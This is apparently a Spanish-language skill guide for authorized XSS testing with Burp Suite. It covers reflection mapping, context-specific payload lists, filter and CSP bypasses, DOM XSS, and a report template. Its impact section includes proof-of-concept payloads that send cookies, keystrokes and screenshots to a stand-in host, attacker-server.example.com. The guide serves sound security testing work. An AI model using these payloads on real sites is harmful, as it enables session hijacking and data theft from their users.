---
name: pruebas-de-vulnerabilidades-xss-con-burpsuite
description: Identificación y validación de vulnerabilidades de Cross-Site Scripting
  utilizando las herramientas scanner, intruder y repeater de Burp Suite durante
  evaluaciones de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- xss
- burpsuite
- owasp
- seguridad-web
- cross-site-scripting
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Pruebas de vulnerabilidades XSS con Burp Suite

## Cuándo utilizar

- Durante pruebas de penetración autorizadas en aplicaciones web para encontrar XSS reflejado, almacenado y basado en DOM
- Al validar hallazgos de XSS reportados por escáneres automatizados de vulnerabilidades
- Para probar la eficacia de la Política de Seguridad de Contenido (CSP) y filtros XSS
- Al evaluar la seguridad del lado del cliente en aplicaciones de página única (SPA)
- Durante programas de recompensas por errores (bug bounty) enfocados en vulnerabilidades XSS

## Requisitos previos

- **Autorización**: Alcance escrito y reglas de compromiso para la aplicación objetivo
- **Burp Suite Professional**: Versión con licencia y capacidades de escaneo activo
- **Navegador**: Firefox o Chromium con el certificado CA de Burp instalado
- **FoxyProxy**: Extensión del navegador configurada para enrutar el tráfico por el proxy de Burp (`127.0.0.1:8080`)
- **Aplicación objetivo**: Acceso autenticado con credenciales de prueba válidas
- **Lista de cargas útiles XSS**: Diccionario personalizado o el conjunto XSS integrado en Burp

## Flujo de trabajo

### Paso 1: Configurar Burp Suite y mapear la aplicación

Configure el proxy y rastree la aplicación para descubrir todos los vectores de entrada.

```
# Burp Suite Configuration
1. Proxy > Options > Proxy Listeners: 127.0.0.1:8080
2. Target > Scope: Add target domain (e.g., *.target.example.com)
3. Dashboard > New Scan > Crawl only > Select target URL
4. Enable "Passive scanning" in Dashboard settings

# Browser Setup
- Install Burp CA: http://burpsuite → CA Certificate
- Import certificate into browser trust store
- Configure proxy: 127.0.0.1:8080
- Browse the application manually to build the site map
```

### Paso 2: Identificar puntos de reflexión con Burp Repeater

Envíe solicitudes a Repeater e inyecte cadenas canario únicas para localizar dónde se refleja la entrada del usuario.

```
# In Burp Repeater, inject a unique canary string into each parameter:
GET /search?q=xsscanary12345 HTTP/1.1
Host: target.example.com

# Check the response for reflections of the canary:
# Search response body for "xsscanary12345"
# Note the context: HTML body, attribute, JavaScript, URL, etc.

# Test multiple injection contexts:
# HTML body: <p>Results for: xsscanary12345</p>
# Attribute: <input value="xsscanary12345">
# JavaScript: var search = "xsscanary12345";
# URL context: <a href="/page?q=xsscanary12345">

# Test with HTML special characters to check encoding:
GET /search?q=xss<>"'&/ HTTP/1.1
Host: target.example.com
# Check which characters are reflected unencoded
```

### Paso 3: Probar XSS reflejado con cargas útiles específicas del contexto

Según el contexto de reflexión, elabore cargas útiles XSS dirigidas.

```
# HTML Body Context - Basic payload
GET /search?q=<script>alert(document.domain)</script> HTTP/1.1
Host: target.example.com

# HTML Attribute Context - Break out of attribute
GET /search?q=" onfocus=alert(document.domain) autofocus=" HTTP/1.1
Host: target.example.com

# JavaScript String Context - Break out of string
GET /search?q=';alert(document.domain)// HTTP/1.1
Host: target.example.com

# Event Handler Context - Use alternative events
GET /search?q=<img src=x onerror=alert(document.domain)> HTTP/1.1
Host: target.example.com

# SVG Context
GET /search?q=<svg onload=alert(document.domain)> HTTP/1.1
Host: target.example.com

# If angle brackets are filtered, try encoding:
GET /search?q=%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
Host: target.example.com
```

### Paso 4: Probar XSS almacenado mediante Burp Intruder

Use Burp Intruder para probar XSS almacenado en campos de entrada como comentarios, perfiles y mensajes.

```
# Burp Intruder Configuration:
# 1. Right-click request > Send to Intruder
# 2. Positions tab: Mark the injectable parameter
# 3. Payloads tab: Load XSS payload list

# Example payload list for Intruder:
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">
"><img src=x onerror=alert(1)>
'-alert(1)-'
\'-alert(1)//

# In Intruder > Options > Grep - Match:
# Add patterns: "alert(1)", "onerror=", "<script>"
# This flags responses where payloads are reflected/stored
```

### Paso 5: Probar XSS basado en DOM

Identifique JavaScript del lado del cliente que procesa entradas de usuario de forma insegura usando DOM Invader de Burp.

```
# Enable DOM Invader in Burp's embedded browser:
# 1. Open Burp's embedded Chromium browser
# 2. Click DOM Invader extension icon > Enable
# 3. Set canary value (e.g., "domxss")

# Common DOM XSS sinks to monitor:
# - document.write()
# - innerHTML
# - outerHTML
# - eval()
# - setTimeout() / setInterval() with string args
# - location.href / location.assign()
# - jQuery .html() / .append()

# Common DOM XSS sources:
# - location.hash
# - location.search
# - document.referrer
# - window.name
# - postMessage data

# Test URL fragment-based DOM XSS:
https://target.example.com/page#<img src=x onerror=alert(1)>

# Test via document.referrer:
# Create a page that links to the target with XSS in the referrer
```

### Paso 6: Omitir filtros XSS y CSP

Cuando las cargas útiles básicas están bloqueadas, utilice técnicas avanzadas para eludir las protecciones.

```
# CSP Analysis - Check response headers:
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com

# Common CSP bypasses:
# If 'unsafe-inline' is allowed:
<script>alert(document.domain)</script>

# If a CDN is whitelisted (e.g., cdnjs.cloudflare.com):
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>

# Filter bypass techniques:
# Case variation: <ScRiPt>alert(1)</ScRiPt>
# Null bytes: <scr%00ipt>alert(1)</script>
# Double encoding: %253Cscript%253Ealert(1)%253C/script%253E
# HTML entities: <img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
# Unicode escapes: <script>\u0061lert(1)</script>

# Use Burp Suite > BApp Store > Install "Hackvertor"
# Encode payloads with Hackvertor tags:
# <@hex_entities>alert(document.domain)<@/hex_entities>
```

### Paso 7: Validar impacto y documentar hallazgos

Confirme la explotabilidad y documente la cadena de ataque completa.

```
# Proof of Concept payload that demonstrates real impact:
# Cookie theft:
<script>
fetch('https://attacker-server.example.com/steal?c='+document.cookie)
</script>

# Session hijacking via XSS:
<script>
new Image().src='https://attacker-server.example.com/log?cookie='+document.cookie;
</script>

# Keylogger payload (demonstrates impact severity):
<script>
document.onkeypress=function(e){
  fetch('https://attacker-server.example.com/keys?k='+e.key);
}
</script>

# Screenshot capture using html2canvas (stored XSS impact):
<script src="https://html2canvas.hertzen.com/dist/html2canvas.min.js"></script>
<script>
html2canvas(document.body).then(function(canvas){
  fetch('https://attacker-server.example.com/screen',{
    method:'POST',body:canvas.toDataURL()
  });
});
</script>

# Document each finding with:
# - URL and parameter
# - Payload used
# - Screenshot of alert/execution
# - Impact assessment
# - Reproduction steps
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| **XSS reflejado** | La carga útil se incluye inmediatamente en la respuesta del servidor a partir de la solicitud HTTP actual |
| **XSS almacenado** | La carga útil persiste en el servidor (base de datos, archivo) y se sirve a otros usuarios |
| **XSS basado en DOM** | La carga útil se procesa completamente en el cliente mediante JavaScript sin reflexión del servidor |
| **Sumidero (Sink) XSS** | Una función JavaScript o propiedad DOM que ejecuta o renderiza entradas no confiables |
| **Fuente (Source) XSS** | Una ubicación donde los datos controlados por el atacante entran en la aplicación del lado del cliente |
| **CSP** | Encabezado Content Security Policy que restringe qué scripts pueden ejecutarse en una página |
| **Codificación según contexto** | Aplicación de la codificación correcta (HTML, JS, URL, CSS) según el contexto de salida |
| **Mutation XSS (mXSS)** | XSS que explota inconsistencias del analizador HTML del navegador durante la serialización del DOM |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Plataforma principal de pruebas con scanner, intruder, repeater y DOM Invader |
| **DOM Invader** | Extensión de navegador integrada de Burp para pruebas de XSS en DOM |
| **Hackvertor** | BApp de Burp para codificación y transformación avanzada de cargas útiles |
| **XSS Hunter** | Plataforma de detección de XSS ciego que captura evidencia de ejecución |
| **Dalfox** | Escáner XSS basado en CLI con análisis de parámetros (`go install github.com/hahwul/dalfox/v2@latest`) |
| **CSP Evaluator** | Herramienta de Google para analizar la eficacia de Content Security Policy |

## Escenarios comunes

### Escenario 1: XSS reflejado en función de búsqueda
Una página de búsqueda refleja el parámetro de consulta en el encabezado de resultados sin codificar. Inyecte `<script>alert(document.domain)</script>` en el parámetro de búsqueda y demuestre el robo de cookies mediante XSS reflejado.

### Escenario 2: XSS almacenado en sistema de comentarios
Un formulario de comentarios de blog sanitiza etiquetas `<script>` pero permite etiquetas `<img>`. Use `<img src=x onerror=alert(document.domain)>` para lograr un XSS almacenado que se dispare para cada visitante que cargue la página.

### Escenario 3: SPA con XSS basado en DOM
Una SPA de React/Angular lee `window.location.hash` y lo inyecta en el DOM mediante `innerHTML`. Use DOM Invader para rastrear el flujo de fuente a sumidero y crear una carga útil en el fragmento de la URL.

### Escenario 4: XSS detrás de WAF con CSP estricto
Un WAF bloquea patrones comunes de XSS y CSP restringe scripts en línea. Descubra un endpoint JSONP en un dominio de la lista permitida y úselo como gadget de script para eludir CSP.

## Formato de salida

```
## XSS Vulnerability Finding

**Vulnerability**: Stored Cross-Site Scripting (XSS)
**Severity**: High (CVSS 8.1)
**Location**: POST /api/comments → `body` parameter
**Type**: Stored XSS
**OWASP Category**: A03:2021 - Injection

### Reproduction Steps
1. Navigate to https://target.example.com/blog/post/123
2. Submit a comment with body: <img src=x onerror=alert(document.domain)>
3. Reload the page; the payload executes in the browser

### Impact
- Session hijacking via cookie theft for all users viewing the page
- Account takeover through session token exfiltration
- Defacement of the blog post page
- Phishing via injected login forms

### CSP Status
- No Content-Security-Policy header present
- X-XSS-Protection header not set

### Recommendation
1. Implement context-aware output encoding (HTML entity encoding for HTML context)
2. Deploy Content Security Policy with strict nonce-based script allowlisting
3. Use DOMPurify library for sanitizing user-generated HTML content
4. Set HttpOnly and Secure flags on session cookies
5. Add X-Content-Type-Options: nosniff header
```
